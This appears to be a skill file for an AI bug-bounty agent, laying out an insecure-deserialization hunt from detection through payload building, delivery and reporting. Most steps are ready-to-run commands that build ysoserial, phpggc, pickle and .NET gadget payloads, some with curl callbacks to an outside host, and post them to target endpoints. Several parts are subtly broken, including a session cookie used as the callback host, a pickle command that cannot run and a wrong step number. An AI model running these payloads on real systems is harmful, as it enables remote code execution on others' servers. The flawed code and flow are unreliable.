---
name: hunt-deserialization
description: "Hunt Insecure Deserialization — Java gadget chains (ysoserial), PHP object injection (phpggc), Python pickle RCE, .NET BinaryFormatter, Ruby Marshal.load, JNDI/Log4Shell. RCE via deserialization is almost always Critical. Use when target runs Java, PHP serialization, Python pickle, .NET, or Ruby on Rails."
sources: hackerone_public
report_count: 22
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "Java serialized objects: AC ED 00 05 hex or rO0= base64 prefix"
  - "PHP serialization: O:8:\"stdClass\":0:{} pattern"
  - "Python pickle: \x80\x04 or \x80\x02 byte signature"
  - "Apache Shiro: rememberMe cookie present"
  - ".NET ViewState: __VIEWSTATE without __VIEWSTATEMAC"
  - "Endpoints: /remoting/, /invoker/, /jmx-console/, /wls-wsat/"
  - "Log4j/JNDI: ${jndi:ldap://...} patterns in user inputs"
requires:
  - "target runs Java, PHP, Python, .NET, or Ruby on Rails"
  - "application accepts serialized data (cookies, POST, URL params)"
skip_if:
  - "target is API-only JSON (no deserialization vectors)"
  - "no endpoints serving serialized objects"
  - "all sensitive inputs validated against deserialization"
related_skills:
  hunt-rce: "Deserialization leads to RCE - chain to hunt-rce"
  hunt-java: "Java ysoserial specific gadgets"
  hunt-php: "PHP object injection chains"

## GRAPH

### 1. DETECT_SERIALIZATION
 type: probe
 action: "Identify deserialization signals in target"
 run: |
   # Java signature detection
   curl -sI "https://$TARGET/" | grep -i "Set-Cookie.*rO0=" && echo "JAVA_SIGNAL"
   # PHP/Python patterns in source
   curl -s "https://$TARGET/" | grep -E "(O:8:|\x80\x04)" && echo "PHP_PYTHON_SIGNAL"
   # Shiro cookie
   curl -sI "https://$TARGET/" | grep -i "rememberMe" && echo "SHIRO_SIGNAL"
   # ViewState check
   curl -s "https://$TARGET/" | grep -i "__VIEWSTATE" | grep -v "__VIEWSTATEMAC" && echo "NET_SIGNAL"
 pass: "Any deserialization signal detected" → 2. BUILD_PAYLOAD
 fail: "No signals found" → 4. NOT_VULNERABLE
 note: "Multiple signals increase confidence"

### 2. BUILD_PAYLOAD
 type: prepare
 action: "Generate language-specific deserialization payload"
 run: |
   # Java ysoserial CommonsCollections
   java -jar ysoserial-all.jar CommonsCollections6 'curl http://$SESSION_COOKIE/collabs' | base64 -w0
   # PHP phar polyglot
   phpggc -p phar -o /tmp/poly.jpg Monolog/RCE1 system id
   # Python pickle RCE
   python3 -c "import pickle,os;base64.b64encode(pickle.dumps(lambda: os.system('curl http://$SESSION_COOKIE/pickle')))"
   # .NET BinaryFormatter
   dotnet YSoSerial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "cmd /c curl http://$SESSION_COOKIE/net"
   # Ruby Marshal
   ruby -e "require 'rubygems'; puts Gem::Requirement.new('1').marshal_dump"
 pass: "Payload generated for detected language" → 3. TEST_DESER
 note: "Use $TARGET specific gadget chains"

### 3. TEST_DESER
 type: exploit
 action: "Deliver payload to deserialization endpoint"
 run: |
   # Java endpoint
   curl -s -X POST "https://$TARGET/wls-wsat/CoordinatorPortType" \
     -H "Content-Type: application/x-java-serialized-object" \
     -H "Cookie: session=$(java -jar ysoserial-all.jar CommonsCollections6 'id' | base64 -w0)" \
     --data-binary @-
   # PHP phar via filesystem call
   curl -s "https://$TARGET/file_exists?path=phar://uploads/poly.jpg/x"
   # Python pickle
   curl -s -X POST "https://$TARGET/api/load" \
     -H "Content-Type: application/octet-stream" \
     --data-binary @/tmp/pickle_payload.pkl
   # .NET ViewState
   curl -s -X POST "https://$TARGET/login" -d "__VIEWSTATE=$(dotnet YSoSerial.exe ...)"
   # Ruby Marshal
   curl -s -X POST "https://$TARGET/api/load" -d "data=$(ruby -e '...')"
 pass: "Payload successfully deserialized and executed" → 4. WRITE_FINDING
 fail: "Payload failed or no execution" → 5. NOT_VULNERABLE
 note: "Look for HTTP callbacks or command output"

### 4. WRITE_FINDING
 type: report
 severity: Critical
 title: "Insecure Deserialization — RCE via {language} gadget"
 evidence:
   - "DNS/HTTP callback from COLLAB host confirming deserialization"
   - "Command execution output (id/whoami/etc)"
   - "Payload source code and delivery method"
   - "Target endpoint and language framework"
 note: "Critical severity due to direct RCE capability"

### 5. NOT_VULNERABLE
 type: report
 severity: none
 action: "No deserialization vectors found or all protected"

## VALIDATION

Before reporting, confirm ALL three:
1. Payload actually executes in target environment (callback received or output observed)
2. Execution occurs with target process privileges (not sandboxed)
3. Vulnerability exists in deployed code, not just test endpoint (verify in production context)

False positives:
- Public read-only pages with serialization but no RCE gadget → Low severity
- APIs with proper validation → Not vulnerable
- Test endpoints not in production → Validate in real environment

## CHAINS

| Finding type | Chain to | Combined impact |
|---|---|---|
| Java ysoserial RCE | hunt-java-rce | Full system compromise via Java process
| PHP object injection | hunt-php-rce | Web server RCE + file system access
| Python pickle RCE | hunt-python-rce | Application process RCE
| .NET BinaryFormatter | hunt-net-rce | Windows service/application RCE
| Ruby Marshal ROS | hunt-ruby-rce | Ruby on Rails process RCE
| Log4Shell JNDI | hunt-log4j | Remote class loading + RCE

## REFERENCES

- ysoserial: https://github.com/frohoff/ysoserial
- phpggc: https://github.com/ambionics/phpggc
- YSoSerial.Net: https://github.com/pimps/YSoSerial
- Log4j Exploit Kit: https://github.com/pimps/JNDI-Exploit-K3it